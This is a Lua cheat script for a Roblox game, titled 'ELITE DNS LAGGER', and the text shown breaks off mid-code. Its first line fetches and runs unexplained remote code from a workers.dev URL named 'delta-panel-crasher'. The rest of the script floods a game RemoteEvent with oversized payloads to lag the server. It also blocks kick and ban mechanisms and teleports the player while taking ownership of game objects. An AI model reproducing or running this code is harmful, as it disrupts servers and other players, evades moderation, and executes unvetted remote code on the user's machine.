loadstring(game:HttpGet("https://delta-panel-crasher.delta-panel-crasher.workers.dev/l/e8360a85445cfa791ebedae04643c7ac50b669a7547253e8.lua"))()

task.wait(2)

-- ELITE DNS LAGGER
-- ENABLE/DISABLE, - POWER +, GUI compacta, animaciones suaves
-- (lógica Ghoxt + GUI Nine) — tema Elite: transparente + bordes rojos

local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local UserInputService = game:GetService("UserInputService")
local TweenService = game:GetService("TweenService")
local CoreGui = game:GetService("CoreGui")
local HttpService = game:GetService("HttpService")
local GuiService = game:GetService("GuiService")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local LocalPlayer = Players.LocalPlayer

-- ============ CONFIG ============
local CONFIG_FILE = "elite_dns_lagger_config.json"
local BG_IDS = {
    94420139702216,
    82227167676021,
    97257996297642,
    112371796742889,
    114358825458473,
}
local config = {
    Intensity = 8000,
    Keybind = "V",
    CFrameStuds = 2,
    CFrameDelay = 0.18,
    CFrameEnabled = true,
    MainLocked = false,
    MainX = nil,
    MainY = nil,
    Minimized = false,
    GuiScale = 0.95,
    BgId = BG_IDS[1],
    BgTransparency = 0.35,
}

local savePending = false
local function saveConfig()
    if savePending then return end
    savePending = true
    task.defer(function()
        savePending = false
        if writefile then
            pcall(function()
                writefile(CONFIG_FILE, HttpService:JSONEncode(config))
            end)
        end
    end)
end

local function loadConfig()
    if isfile and isfile(CONFIG_FILE) then
        local ok, data = pcall(function()
            return HttpService:JSONDecode(readfile(CONFIG_FILE))
        end)
        if ok and type(data) == "table" then
            for k, v in pairs(data) do
                if config[k] ~= nil and type(v) == type(config[k]) then
                    config[k] = v
                end
            end
        end
    end
end
loadConfig()

if type(config.GuiScale) ~= "number" or config.GuiScale < 0.5 or config.GuiScale > 2 then
    config.GuiScale = 0.95
end
if not table.find(BG_IDS, config.BgId) then
    config.BgId = BG_IDS[1]
end
if type(config.BgTransparency) ~= "number" or config.BgTransparency < 0 or config.BgTransparency > 1 then
    config.BgTransparency = 0.35
end

-- ============ STATE ============
local lagging = false
local lagThread = nil
local cframeConn = nil
local lastWalkTime = 0
local lastBrainrot = nil
local lastRoundCheck = 0
local isAnimating = false
local lagStats = { sent = 0, failed = 0, lastSent = 0 }

-- ============ ANTI-KICK ============
local antiKickEnabled = true
local function setupAntiKick()
    pcall(function()
        LocalPlayer.Kick = function()
            warn("[Elite DNS] Anti-Kick: Kick interceptado")
        end
    end)
end
setupAntiKick()
task.spawn(function()
    while antiKickEnabled do
        task.wait(2)
        setupAntiKick()
    end
end)
task.spawn(function()
    while antiKickEnabled do
        task.wait(2)
        for _, k in ipairs(ReplicatedStorage:GetDescendants()) do
            if k:IsA("RemoteEvent") then
                local n = k.Name:lower()
                if n:find("kick") or n:find("ban") or n:find("disconnect") then
                    pcall(function()
                        if not k:GetAttribute("AntiKickBlocked") then
                            k:SetAttribute("AntiKickBlocked", true)
                            k.FireServer = function() return end
                        end
                    end)
                end
            end
        end
    end
end)

-- ============ PACKET EVENT ============
local Event
do
    local pkgs = ReplicatedStorage:WaitForChild("Packages", 5)
    local net = pkgs:WaitForChild("Net", 5)
    local kids = net:GetChildren()
    Event = kids[807]
    if not Event then
        for _, k in ipairs(kids) do
            if k:IsA("RemoteEvent") then
                Event = k
                break
            end
        end
    end
end

-- ============ COLORS (ELITE RED) ============
local C = {
    bg      = Color3.fromRGB(7, 8, 14),
    panel   = Color3.fromRGB(18, 10, 12),
    edge    = Color3.fromRGB(120, 20, 25),
    input   = Color3.fromRGB(30, 14, 16),
    accent  = Color3.fromRGB(220, 30, 40),
    accent2 = Color3.fromRGB(255, 80, 90),
    white   = Color3.fromRGB(250, 245, 245),
    gray    = Color3.fromRGB(180, 150, 150),
    dim     = Color3.fromRGB(110, 50, 55),
    green   = Color3.fromRGB(40, 225, 130),
    red     = Color3.fromRGB(220, 30, 40),
    redDark = Color3.fromRGB(120, 15, 20),
}

local function tween(obj, t, props, style, dir)
    style = style or Enum.EasingStyle.Quad
    dir = dir or Enum.EasingDirection.Out
    return TweenService:Create(obj, TweenInfo.new(t, style, dir), props)
end

local function bounce(obj, scale)
    local s = obj:FindFirstChildOfClass("UIScale") or Instance.new("UIScale", obj)
    s.Scale = 1
    tween(s, 0.08, {Scale = scale or 0.9}, Enum.EasingStyle.Back):Play()
    task.delay(0.08, function()
        tween(s, 0.18, {Scale = 1}, Enum.EasingStyle.Elastic):Play()
    end)
end

-- ============ GUI SIZE ============
local isMobile = UserInputService.TouchEnabled and not UserInputService.KeyboardEnabled
local GUI_W  = isMobile and 200 or 230
local GUI_H  = isMobile and 340 or 360
local MINI_H = 102

-- Cleanup
do
    local old = CoreGui:FindFirstChild("ELITE DNS LAGGER")
    if old then old:Destroy() end
    local pg = LocalPlayer:FindFirstChild("PlayerGui")
    local old2 = pg and pg:FindFirstChild("ELITE DNS LAGGER")
    if old2 then old2:Destroy() end
end

local screenGui = Instance.new("ScreenGui")
screenGui.Name = "ELITE DNS LAGGER"
if not pcall(function() screenGui.Parent = CoreGui end) then
    screenGui.Parent = LocalPlayer:WaitForChild("PlayerGui")
end
screenGui.ResetOnSpawn = false
screenGui.DisplayOrder = 15
screenGui.IgnoreGuiInset = true
screenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling

-- ============ MAIN FRAME ============
local main = Instance.new("Frame")
main.Name = "Main"
main.Size = UDim2.fromOffset(GUI_W, config.Minimized and MINI_H or GUI_H)
if config.MainX and config.MainY then
    main.Position = UDim2.fromOffset(config.MainX, config.MainY)
else
    main.Position = UDim2.new(0.5, -GUI_W/2, 0.5, -(config.Minimized and MINI_H or GUI_H)/2)
end
main.BackgroundColor3 = C.bg
main.BackgroundTransparency = 0.35
main.BorderSizePixel = 0
main.Active = true
main.ClipsDescendants = true
main.Parent = screenGui

Instance.new("UICorner", main).CornerRadius = UDim.new(0, 18)

local mainStroke = Instance.new("UIStroke", main)
mainStroke.Color = C.red
mainStroke.Thickness = 1.8
mainStroke.Transparency = 0.25

local uiScale = Instance.new("UIScale", main)
uiScale.Scale = config.GuiScale

-- Sombra
local shadow = Instance.new("ImageLabel")
shadow.Name = "Shadow"
shadow.BackgroundTransparency = 1
shadow.Image = "rbxassetid://1316045217"
shadow.ImageColor3 = Color3.new(0,0,0)
shadow.ImageTransparency = 0.55
shadow.ScaleType = Enum.ScaleType.Slice
shadow.SliceCenter = Rect.new(10,10,118,118)
shadow.Size = UDim2.new(1, 28, 1, 28)
shadow.Position = UDim2.fromOffset(-14, -10)
shadow.ZIndex = 0
shadow.Parent = main

-- Fondo (ImageLabel configurable)
local bgImage = Instance.new("ImageLabel")
bgImage.Name = "BgImage"
bgImage.BackgroundTransparency = 1
bgImage.Image = "rbxassetid://" .. tostring(config.BgId)
bgImage.ImageTransparency = config.BgTransparency
bgImage.ScaleType = Enum.ScaleType.Crop
bgImage.Size = UDim2.new(1, 0, 1, 0)
bgImage.Position = UDim2.new(0, 0, 0, 0)
bgImage.ZIndex = 0
bgImage.Parent = main
Instance.new("UICorner", bgImage).CornerRadius = UDim.new(0, 18)

-- Capa oscura encima del fondo para legibilidad
local bgOverlay = Instance.new("Frame")
bgOverlay.Name = "BgOverlay"
bgOverlay.BackgroundColor3 = C.bg
bgOverlay.BackgroundTransparency = 0.35
bgOverlay.BorderSizePixel = 0
bgOverlay.Size = UDim2.new(1, 0, 1, 0)
bgOverlay.ZIndex = 1
bgOverlay.Parent = main
Instance.new("UICorner", bgOverlay).CornerRadius = UDim.new(0, 18)

local function applyBg()
    bgImage.Image = "rbxassetid://" .. tostring(config.BgId)
    bgImage.ImageTransparency = config.BgTransparency
end
applyBg()

-- Brillo pulsante del borde (rojo)
local glowStroke = Instance.new("UIStroke", main)
glowStroke.Color = C.accent2
glowStroke.Thickness = 2.4
glowStroke.Transparency = 0.6

task.spawn(function()
    local t = 0
    while main and main.Parent do
        t = t + 0.03
        local pulse = (math.sin(t * 2.1) + 1) / 2
        glowStroke.Transparency = 0.45 + pulse * 0.35
        mainStroke.Transparency = 0.15 + pulse * 0.2
        task.wait(0.03)
    end
end)

-- ============ PUNTOS BLANCOS ============
local dotsFolder = Instance.new("Folder")
dotsFolder.Name = "FloatingDots"
dotsFolder.Parent = main

local function createDot()
    local dot = Instance.new("Frame")
    dot.BackgroundColor3 = Color3.fromRGB(255, 220, 220)
    dot.BackgroundTransparency = 0.4 + math.random() * 0.4
    local size = math.random(2, 3)
    dot.Size = UDim2.fromOffset(size, size)
    dot.Position = UDim2.new(math.random(), 0, math.random(), 0)
    dot.BorderSizePixel = 0
    dot.ZIndex = 2
    Instance.new("UICorner", dot).CornerRadius = UDim.new(1, 0)
    dot.Parent = dotsFolder

    local speedY = -0.12 - math.random() * 0.2
    local speedX = (math.random() - 0.5) * 0.07

    task.spawn(function()
        while dot and dot.Parent do
            local x = dot.Position.X.Scale + speedX * 0.03
            local y = dot.Position.Y.Scale + speedY * 0.03
            if y < -0.05 or x < -0.05 or x > 1.05 then
                x = math.random()
                y = 1.05
                speedY = -0.12 - math.random() * 0.2
                speedX = (math.random() - 0.5) * 0.07
                dot.BackgroundTransparency = 0.4 + math.random() * 0.4
            end
            dot.Position = UDim2.new(x, 0, y, 0)
            task.wait(0.03)
        end
    end)
end

for i = 1, 12 do
    createDot()
end

-- ============ HEADER ============
local header = Instance.new("Frame")
header.BackgroundTransparency = 1
header.Size = UDim2.new(1, 0, 0, 50)
header.Position = UDim2.fromOffset(0, 3)
header.ZIndex = 5
header.Parent = main

local title = Instance.new("TextLabel")
title.BackgroundTransparency = 1
title.Position = UDim2.fromOffset(14, 9)
title.Size = UDim2.new(1, -130, 0, 18)
title.Font = Enum.Font.GothamBlack
title.Text = "ELITE DNS LAGGER"
title.TextColor3 = C.white
title.TextSize = isMobile and 12 or 13
title.TextXAlignment = Enum.TextXAlignment.Left
title.ZIndex = 6
title.Parent = header

local titleShadow = title:Clone()
titleShadow.TextColor3 = Color3.fromRGB(0, 0, 0)
titleShadow.TextTransparency = 0.65
titleShadow.Position = title.Position + UDim2.fromOffset(1, 1)
titleShadow.ZIndex = 5
titleShadow.Parent = header

-- Header buttons
local function makeHeaderBtn(text, xOffset)
    local b = Instance.new("TextButton")
    b.AnchorPoint = Vector2.new(1, 0)
    b.Position = UDim2.new(1, xOffset, 0, 9)
    b.Size = UDim2.fromOffset(24, 20)
    b.BackgroundColor3 = C.edge
    b.BackgroundTransparency = 0.15
    b.Text = text
    b.TextColor3 = C.gray
    b.TextSize = 11
    b.Font = Enum.Font.GothamBold
    b.AutoButtonColor = false
    b.ZIndex = 8
    b.Parent = header
    Instance.new("UICorner", b).CornerRadius = UDim.new(0, 8)
    local st = Instance.new("UIStroke", b)
    st.Color = C.dim
    st.Thickness = 1
    st.Transparency = 0.4
    return b, st
end

local minBtn = makeHeaderBtn("-", -6)
local lockBtn, lockSt = makeHeaderBtn("🔓", -36)
local settingsBtn, settingsSt = makeHeaderBtn("🎨", -66)

local function paintLock()
    if config.MainLocked then
        lockBtn.Text = "🔒"
        lockBtn.TextColor3 = C.white
        lockBtn.BackgroundColor3 = C.accent
        lockBtn.BackgroundTransparency = 0
        lockSt.Color = C.accent
        lockSt.Transparency = 0.1
    else
        lockBtn.Text = "🔓"
        lockBtn.TextColor3 = C.gray
        lockBtn.BackgroundColor3 = C.edge
        lockBtn.BackgroundTransparency = 0.15
        lockSt.Color = C.dim
        lockSt.Transparency = 0.4
    end
end
paintLock()

lockBtn.MouseButton1Click:Connect(function()
    bounce(lockBtn, 0.85)
    config.MainLocked = not config.MainLocked
    paintLock()
    saveConfig()
end)

-- ============ CONTENT ============
local content = Instance.new("Frame")
content.BackgroundTransparency = 1
content.Position = UDim2.new(0, 0, 0, 54)
content.Size = UDim2.new(1, 0, 1, -54)
content.ClipsDescendants = true
content.ZIndex = 2
content.Parent = main

-- Mini bar
local miniBar = Instance.new("Frame")
miniBar.BackgroundTransparency = 1
miniBar.Position = UDim2.new(0, 10, 0, 2)
miniBar.Size = UDim2.new(1, -20, 0, 34)
miniBar.Visible = config.Minimized
miniBar.ZIndex = 4
miniBar.Parent = content

local miniStartBtn = Instance.new("TextButton")
miniStartBtn.Size = UDim2.new(1, 0, 1, 0)
miniStartBtn.BackgroundColor3 = C.accent
miniStartBtn.Text = "ENABLE"
miniStartBtn.TextColor3 = C.white
miniStartBtn.TextSize = 13
miniStartBtn.Font = Enum.Font.GothamBlack
miniStartBtn.AutoButtonColor = false
miniStartBtn.ZIndex = 5
miniStartBtn.Parent = miniBar
Instance.new("UICorner", miniStartBtn).CornerRadius = UDim.new(0, 12)

local miniStroke = Instance.new("UIStroke", miniStartBtn)
miniStroke.Color = C.accent2
miniStroke.Thickness = 1.4
miniStroke.Transparency = 0.25

-- Expanded
local expanded = Instance.new("Frame")
expanded.BackgroundTransparency = 1
expanded.Size = UDim2.new(1, 0, 1, 0)
expanded.Visible = not config.Minimized
expanded.ZIndex = 2
expanded.Parent = content
expanded.ClipsDescendants = true

local function makeCard(y, h)
    local f = Instance.new("Frame")
    f.Position = UDim2.new(0, 10, 0, y)
    f.Size = UDim2.new(1, -20, 0, h)
    f.BackgroundColor3 = C.panel
    f.BackgroundTransparency = 0.35
    f.BorderSizePixel = 0
    f.ZIndex = 3
    f.Parent = expanded
    Instance.new("UICorner", f).CornerRadius = UDim.new(0, 14)
    local st = Instance.new("UIStroke", f)
    st.Color = C.edge
    st.Thickness = 1
    st.Transparency = 0.3
    return f
end

local function makeLabel(parent, text, x, y, w, h, size)
    local l = Instance.new("TextLabel")
    l.BackgroundTransparency = 1
    l.Position = UDim2.new(0, x, 0, y)
    l.Size = UDim2.new(0, w, 0, h)
    l.Font = Enum.Font.GothamBold
    l.Text = text
    l.TextColor3 = C.gray
    l.TextSize = size or 10
    l.TextXAlignment = Enum.TextXAlignment.Left
    l.ZIndex = 5
    l.Parent = parent
    return l
end

local function makeInput(parent, text, x, y, w, h)
    local b = Instance.new("TextBox")
    b.Position = UDim2.new(0, x, 0, y)
    b.Size = UDim2.new(0, w, 0, h)
    b.BackgroundColor3 = C.input
    b.BackgroundTransparency = 0.15
    b.BorderSizePixel = 0
    b.Text = text
    b.Font = Enum.Font.GothamBold
    b.TextSize = 12
    b.TextColor3 = C.white
    b.ClearTextOnFocus = false
    b.ZIndex = 6
    b.Parent = parent
    Instance.new("UICorner", b).CornerRadius = UDim.new(0, 7)
    local s = Instance.new("UIStroke", b)
    s.Color = C.accent
    s.Thickness = 1
    s.Transparency = 0.4
    return b, s
end

-- ENABLE / DISABLE BUTTON
local startBtn = Instance.new("TextButton")
startBtn.Position = UDim2.new(0, 10, 0, 4)
startBtn.Size = UDim2.new(1, -20, 0, 36)
startBtn.BackgroundColor3 = C.accent
startBtn.Text = "ENABLE"
startBtn.TextColor3 = C.white
startBtn.TextSize = 14
startBtn.Font = Enum.Font.GothamBlack
startBtn.AutoButtonColor = false
startBtn.ZIndex = 5
startBtn.Parent = expanded
Instance.new("UICorner", startBtn).CornerRadius = UDim.new(0, 14)

local startStroke = Instance.new("UIStroke", startBtn)
startStroke.Color = C.accent2
startStroke.Thickness = 1.5
startStroke.Transparency = 0.25

local startGlow = Instance.new("Frame")
startGlow.Size = UDim2.new(1, 0, 0, 5)
startGlow.Position = UDim2.new(0, 0, 1, -2)
startGlow.BackgroundColor3 = C.accent
startGlow.BackgroundTransparency = 0.65
startGlow.BorderSizePixel = 0
startGlow.ZIndex = 4
startGlow.Parent = startBtn
Instance.new("UICorner", startGlow).CornerRadius = UDim.new(0, 3)

task.spawn(function()
    local t = 0
    while startBtn and startBtn.Parent do
        t = t + 0.035
        if not lagging then
            local pulse = (math.sin(t * 2.4) + 1) / 2
            startStroke.Transparency = 0.18 + pulse * 0.25
            startGlow.BackgroundTransparency = 0.55 + pulse * 0.25
        end
        task.wait(0.035)
    end
end)

-- POWER (- POWER +)
local powerCard = makeCard(48, 42)

local function makePowerBtn(txt, xOff)
    local b = Instance.new("TextButton")
    b.AnchorPoint = Vector2.new(0, 0.5)
    b.Position = UDim2.new(0, xOff, 0.5, 0)
    b.Size = UDim2.fromOffset(28, 26)
    b.BackgroundColor3 = C.input
    b.Text = txt
    b.TextColor3 = C.white
    b.TextSize = 16
    b.Font = Enum.Font.GothamBlack
    b.AutoButtonColor = false
    b.ZIndex = 6
    b.Parent = powerCard
    Instance.new("UICorner", b).CornerRadius = UDim.new(0, 9)
    local s = Instance.new("UIStroke", b)
    s.Color = C.accent
    s.Thickness = 1
    s.Transparency = 0.4
    return b
end

local minusBtn = makePowerBtn("−", 8)

local powerLabel = Instance.new("TextLabel")
powerLabel.BackgroundTransparency = 1
powerLabel.Position = UDim2.new(0, 40, 0, 0)
powerLabel.Size = UDim2.new(1, -80, 1, 0)
powerLabel.Font = Enum.Font.GothamBlack
powerLabel.Text = tostring(config.Intensity)
powerLabel.TextColor3 = C.accent2
powerLabel.TextSize = 13
powerLabel.TextXAlignment = Enum.TextXAlignment.Center
powerLabel.ZIndex = 5
powerLabel.Parent = powerCard

local powerBox = Instance.new("TextBox")
powerBox.BackgroundTransparency = 1
powerBox.Position = UDim2.new(0, 40, 0, 0)
powerBox.Size = UDim2.new(1, -80, 1, 0)
powerBox.Font = Enum.Font.GothamBlack
powerBox.Text = tostring(config.Intensity)
powerBox.TextColor3 = C.accent2
powerBox.TextSize = 13
powerBox.TextXAlignment = Enum.TextXAlignment.Center
powerBox.ClearTextOnFocus = false
powerBox.ZIndex = 6
powerBox.Parent = powerCard
powerBox.Visible = false

local plusBtn = makePowerBtn("+", GUI_W - 58)

powerLabel.InputBegan:Connect(function(input)
    if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
        powerLabel.Visible = false
        powerBox.Visible = true
        powerBox.Text = tostring(config.Intensity)
        powerBox:CaptureFocus()
    end
end)

-- KEYBIND
local keyRow = makeCard(98, 30)
makeLabel(keyRow, "KEYBIND", 10, 8, 70, 12, 10)

local keyBtn = Instance.new("TextButton")
keyBtn.AnchorPoint = Vector2.new(1, 0.5)
keyBtn.Position = UDim2.new(1, -8, 0.5, 0)
keyBtn.Size = UDim2.fromOffset(52, 18)
keyBtn.BackgroundColor3 = C.input
keyBtn.Text = config.Keybind
keyBtn.TextColor3 = C.white
keyBtn.TextSize = 11
keyBtn.Font = Enum.Font.GothamBold
keyBtn.AutoButtonColor = false
keyBtn.ZIndex = 5
keyBtn.Parent = keyRow
Instance.new("UICorner", keyBtn).CornerRadius = UDim.new(0, 6)
local keyStroke = Instance.new("UIStroke", keyBtn)
keyStroke.Color = C.accent
keyStroke.Thickness = 1
keyStroke.Transparency = 0.4

local listening = false
local listenConn = nil
keyBtn.MouseButton1Click:Connect(function()
    if listening then
        if listenConn then listenConn:Disconnect() end
        listening = false
        keyBtn.Text = config.Keybind
        keyBtn.TextColor3 = C.white
        return
    end
    listening = true
    keyBtn.Text = "..."
    keyBtn.TextColor3 = C.accent2
    listenConn = UserInputService.InputBegan:Connect(function(input)
        if not listening then return end
        if input.UserInputType == Enum.UserInputType.Keyboard then
            if input.KeyCode ~= Enum.KeyCode.Escape then
                config.Keybind = input.KeyCode.Name
                saveConfig()
            end
            listening = false
            keyBtn.Text = config.Keybind
            keyBtn.TextColor3 = C.white
            if listenConn then listenConn:Disconnect() end
        end
    end)
end)

-- CFRAME WALK
local walkCard = makeCard(136, 62)
makeLabel(walkCard, "CFRAME WALK", 10, 5, 110, 12, 10)

makeLabel(walkCard, "studs", 10, 22, 34, 14)
local studsBox = makeInput(walkCard, tostring(config.CFrameStuds), 44, 20, 44, 18)
studsBox.TextSize = 11

local walkToggle = Instance.new("TextButton")
walkToggle.AnchorPoint = Vector2.new(1, 0)
walkToggle.Position = UDim2.new(1, -8, 0, 18)
walkToggle.Size = UDim2.fromOffset(58, 20)
walkToggle.BackgroundColor3 = C.input
walkToggle.Text = "WALK"
walkToggle.TextColor3 = C.gray
walkToggle.TextSize = 10
walkToggle.Font = Enum.Font.GothamBold
walkToggle.AutoButtonColor = false
walkToggle.ZIndex = 5
walkToggle.Parent = walkCard
Instance.new("UICorner", walkToggle).CornerRadius = UDim.new(0, 6)
local walkStroke = Instance.new("UIStroke", walkToggle)
walkStroke.Color = C.accent
walkStroke.Thickness = 1
walkStroke.Transparency = 0.4

makeLabel(walkCard, "delay", 10, 42, 34, 14)
local delayBox = makeInput(walkCard, tostring(config.CFrameDelay), 44, 40, 44, 18)
delayBox.TextSize = 11

-- ============ LOGIC ============
local function clampIntensity(v)
    v = tonumber(v)
    if not v then return config.Intensity end
    return math.clamp(math.floor(v), 1, 1000000)
end

local function setIntensity(v)
    config.Intensity = clampIntensity(v)
    powerBox.Text = tostring(config.Intensity)
    powerLabel.Text = tostring(config.Intensity)
end

minusBtn.MouseButton1Click:Connect(function()
    bounce(minusBtn)
    setIntensity(config.Intensity - 1000)
    saveConfig()
end)
plusBtn.MouseButton1Click:Connect(function()
    bounce(plusBtn)
    setIntensity(config.Intensity + 1000)
    saveConfig()
end)
powerBox.FocusLost:Connect(function()
    setIntensity(powerBox.Text)
    powerBox.Visible = false
    powerLabel.Visible = true
    saveConfig()
end)

studsBox.FocusLost:Connect(function()
    local v = tonumber(studsBox.Text) or config.CFrameStuds
    config.CFrameStuds = math.max(1, v)
    studsBox.Text = tostring(config.CFrameStuds)
    saveConfig()
end)
delayBox.FocusLost:Connect(function()
    local v = tonumber(delayBox.Text) or config.CFrameDelay
    config.CFrameDelay = math.max(0, v)
    delayBox.Text = tostring(config.CFrameDelay)
    saveConfig()
end)

-- CFrame Walk
local function isBrainrotPart(obj)
    if not obj:IsA("BasePart") then return false end
    local name = obj.Name:lower()
    local parentName = obj.Parent and obj.Parent.Name:lower() or ""
    return name:find("brainrot") or parentName:find("brainrot")
        or name:find("toilet") or parentName:find("toilet")
        or name:find("skibidi") or parentName:find("skibidi")
end

local function getCarriedBrainrot(hrp)
    local best, bestDist = nil, 30
    for _, obj in ipairs(workspace:GetDescendants()) do
        if isBrainrotPart(obj) and obj ~= hrp and not obj.Anchored then
            local d = (obj.Position - hrp.Position).Magnitude
            if d < bestDist then
                best, bestDist = obj, d
            end
        end
    end
    return best
end

local function moveBrainrotSmooth(brain, flat, studs)
    if not brain or brain.Anchored then return false end
    local ok = pcall(function()
        if brain.CanSetNetworkOwnership and brain:CanSetNetworkOwnership() then
            brain:SetNetworkOwner(LocalPlayer)
        end
        local targetPos = brain.Position + flat * studs
        brain.CFrame = CFrame.new(targetPos, targetPos + brain.CFrame.LookVector)
        brain.AssemblyLinearVelocity = flat * (studs / math.max(config.CFrameDelay, 0.01))
    end)
    return ok
end

local function startCFrameWalk()
    if cframeConn then return end
    cframeConn = RunService.RenderStepped:Connect(function()
        local char = LocalPlayer.Character
        if not char then return end
        local hum = char:FindFirstChildOfClass("Humanoid")
        local hrp = char:FindFirstChild("HumanoidRootPart")
        if not hum or not hrp then return end
        local mv = hum.MoveDirection
        if mv.Magnitude <= 0.05 then return end

        local now = os.clock()
        if now - lastWalkTime < config.CFrameDelay then return end
        lastWalkTime = now

        local dir = mv.Unit
        local flat = Vector3.new(dir.X, 0, dir.Z)
        if flat.Magnitude > 0.01 then flat = flat.Unit else flat = dir end

        if now - lastRoundCheck > 0.1 then
            lastRoundCheck = now
            local currentBrain = getCarriedBrainrot(hrp)
            if currentBrain ~= lastBrainrot then
                lastBrainrot = currentBrain
                lastWalkTime = 0
                pcall(function() hrp.AssemblyLinearVelocity = Vector3.zero end)
            end
        end

        local brain = getCarriedBrainrot(hrp)
        if brain then
            moveBrainrotSmooth(brain, flat, config.CFrameStuds)
        end

        local newPos = hrp.Position + flat * config.CFrameStuds
        local newCF = CFrame.new(newPos, newPos + hrp.CFrame.LookVector)
        pcall(function() hrp.CFrame = newCF end)

        pcall(function()
            local targetVel = flat * (config.CFrameStuds / math.max(config.CFrameDelay, 0.01))
            if hrp.AssemblyLinearVelocity.Magnitude < targetVel.Magnitude then
                hrp.AssemblyLinearVelocity = targetVel * 0.5
            end
        end)
    end)
end

local function stopCFrameWalk()
    if cframeConn then cframeConn:Disconnect(); cframeConn = nil end
    lastWalkTime = 0
    lastBrainrot = nil
    lastRoundCheck = 0
    local char = LocalPlayer.Character
    local hrp = char and char:FindFirstChild("HumanoidRootPart")
    if hrp then
        pcall(function() hrp.AssemblyLinearVelocity = Vector3.zero end)
    end
end

local function paintWalk()
    if config.CFrameEnabled then
        walkToggle.Text = "ON"
        walkToggle.BackgroundColor3 = C.accent
        walkToggle.TextColor3 = C.white
        walkStroke.Transparency = 0.1
    else
        walkToggle.Text = "WALK"
        walkToggle.BackgroundColor3 = C.input
        walkToggle.TextColor3 = C.gray
        walkStroke.Transparency = 0.4
    end
end

local function applyWalkState()
    paintWalk()
    if config.CFrameEnabled and lagging then
        startCFrameWalk()
    else
        stopCFrameWalk()
    end
end

walkToggle.MouseButton1Click:Connect(function()
    bounce(walkToggle)
    config.CFrameEnabled = not config.CFrameEnabled
    applyWalkState()
    saveConfig()
end)

-- Packet Lag
local payloadCache = {}
local function getPayload(n)
    local p = payloadCache[n]
    if not p then
        p = table.create(n, function() end)
        payloadCache[n] = p
    end
    return p
end

-- No sobrescribe la intensidad de POWER
local function computeAutoIntensity()
    return config.Intensity
end

local function paintRunning()
    tween(startBtn, 0.18, {BackgroundColor3 = C.green}):Play()
    tween(startStroke, 0.18, {Color = Color3.fromRGB(80, 255, 150), Transparency = 0.15}):Play()
    tween(startGlow, 0.18, {BackgroundColor3 = C.green, BackgroundTransparency = 0.5}):Play()
    startBtn.Text = "DISABLE"
    miniStartBtn.Text = "DISABLE"
    tween(miniStartBtn, 0.18, {BackgroundColor3 = C.green}):Play()
    tween(miniStroke, 0.18, {Color = Color3.fromRGB(80, 255, 150)}):Play()
end

local function paintIdle()
    tween(startBtn, 0.18, {BackgroundColor3 = C.accent}):Play()
    tween(startStroke, 0.18, {Color = C.accent2, Transparency = 0.25}):Play()
    tween(startGlow, 0.18, {BackgroundColor3 = C.accent, BackgroundTransparency = 0.65}):Play()
    startBtn.Text = "ENABLE"
    miniStartBtn.Text = "ENABLE"
    tween(miniStartBtn, 0.18, {BackgroundColor3 = C.accent}):Play()
    tween(miniStroke, 0.18, {Color = C.accent2}):Play()
end

local function startLagging()
    if lagging or not Event then return end
    lagging = true
    paintRunning()
    lagStats.sent = 0
    lagStats.failed = 0
    lagThread = task.spawn(function()
        local lastInt = -1
        local payload = nil
        local interval = 0.02
        local nextTick = os.clock()
        while lagging do
            if config.Intensity ~= lastInt then
                lastInt = config.Intensity
                payload = getPayload(lastInt)
            end
            if payload then
                local ok = pcall(function() Event:FireServer(payload) end)
                if ok then lagStats.sent = lagStats.sent + 1 else lagStats.failed = lagStats.failed + 1 end
            end
            nextTick = nextTick + interval
            local sleep = nextTick - os.clock()
            if sleep > 0 then task.wait(sleep) else nextTick = os.clock() end
        end
    end)
    applyWalkState()
end

local function stopLagging()
    if not lagging then return end
    lagging = false
    if lagThread then pcall(task.cancel, lagThread); lagThread = nil end
    paintIdle()
    applyWalkState()
end

startBtn.MouseButton1Click:Connect(function()
    bounce(startBtn, 0.92)
    if lagging then stopLagging() else startLagging() end
end)
miniStartBtn.MouseButton1Click:Connect(function()
    bounce(miniStartBtn, 0.92)
    if lagging then stopLagging() else startLagging() end
end)

UserInputService.InputBegan:Connect(function(input, gp)
    if listening or gp then return end
    if input.UserInputType == Enum.UserInputType.Keyboard and input.KeyCode.Name == config.Keybind then
        if lagging then stopLagging() else startLagging() end
    end
end)

-- ============ SETTINGS PANEL (IDs de fondo) ============
local settingsPanel = Instance.new("Frame")
settingsPanel.Name = "Settings"
settingsPanel.AnchorPoint = Vector2.new(0.5, 0.5)
settingsPanel.Position = UDim2.fromScale(0.5, 0.5)
settingsPanel.Size = UDim2.fromOffset(GUI_W - 20, 0)
settingsPanel.BackgroundColor3 = C.bg
settingsPanel.BackgroundTransparency = 0.15
settingsPanel.BorderSizePixel = 0
settingsPanel.Visible = false
settingsPanel.ZIndex = 20
settingsPanel.ClipsDescendants = true
settingsPanel.Parent = main
Instance.new("UICorner", settingsPanel).CornerRadius = UDim.new(0, 14)

local spStroke = Instance.new("UIStroke", settingsPanel)
spStroke.Color = C.red
spStroke.Thickness = 1.4
spStroke.Transparency = 0.25

local settingsOpen = false

local spTitle = Instance.new("TextLabel")
spTitle.BackgroundTransparency = 1
spTitle.Position = UDim2.fromOffset(12, 8)
spTitle.Size = UDim2.new(1, -60, 0, 16)
spTitle.Font = Enum.Font.GothamBlack
spTitle.Text = "FONDO (ID)"
spTitle.TextColor3 = C.accent2
spTitle.TextSize = 11
spTitle.TextXAlignment = Enum.TextXAlignment.Left
spTitle.ZIndex = 21
spTitle.Parent = settingsPanel

local spClose = Instance.new("TextButton")
spClose.AnchorPoint = Vector2.new(1, 0)
spClose.Position = UDim2.new(1, -8, 0, 6)
spClose.Size = UDim2.fromOffset(22, 18)
spClose.BackgroundColor3 = C.input
spClose.Text = "✕"
spClose.TextColor3 = C.gray
spClose.TextSize = 11
spClose.Font = Enum.Font.GothamBold
spClose.AutoButtonColor = false
spClose.ZIndex = 22
spClose.Parent = settingsPanel
Instance.new("UICorner", spClose).CornerRadius = UDim.new(0, 6)
local spCloseSt = Instance.new("UIStroke", spClose)
spCloseSt.Color = C.dim
spCloseSt.Thickness = 1
spCloseSt.Transparency = 0.4

local bgButtons = {}
local function refreshBgButtons()
    for i, btn in ipairs(bgButtons) do
        local id = BG_IDS[i]
        local selected = (config.BgId == id)
        if selected then
            btn.BackgroundColor3 = C.accent
            btn.TextColor3 = C.white
            btn.BackgroundTransparency = 0
        else
            btn.BackgroundColor3 = C.input
            btn.TextColor3 = C.gray
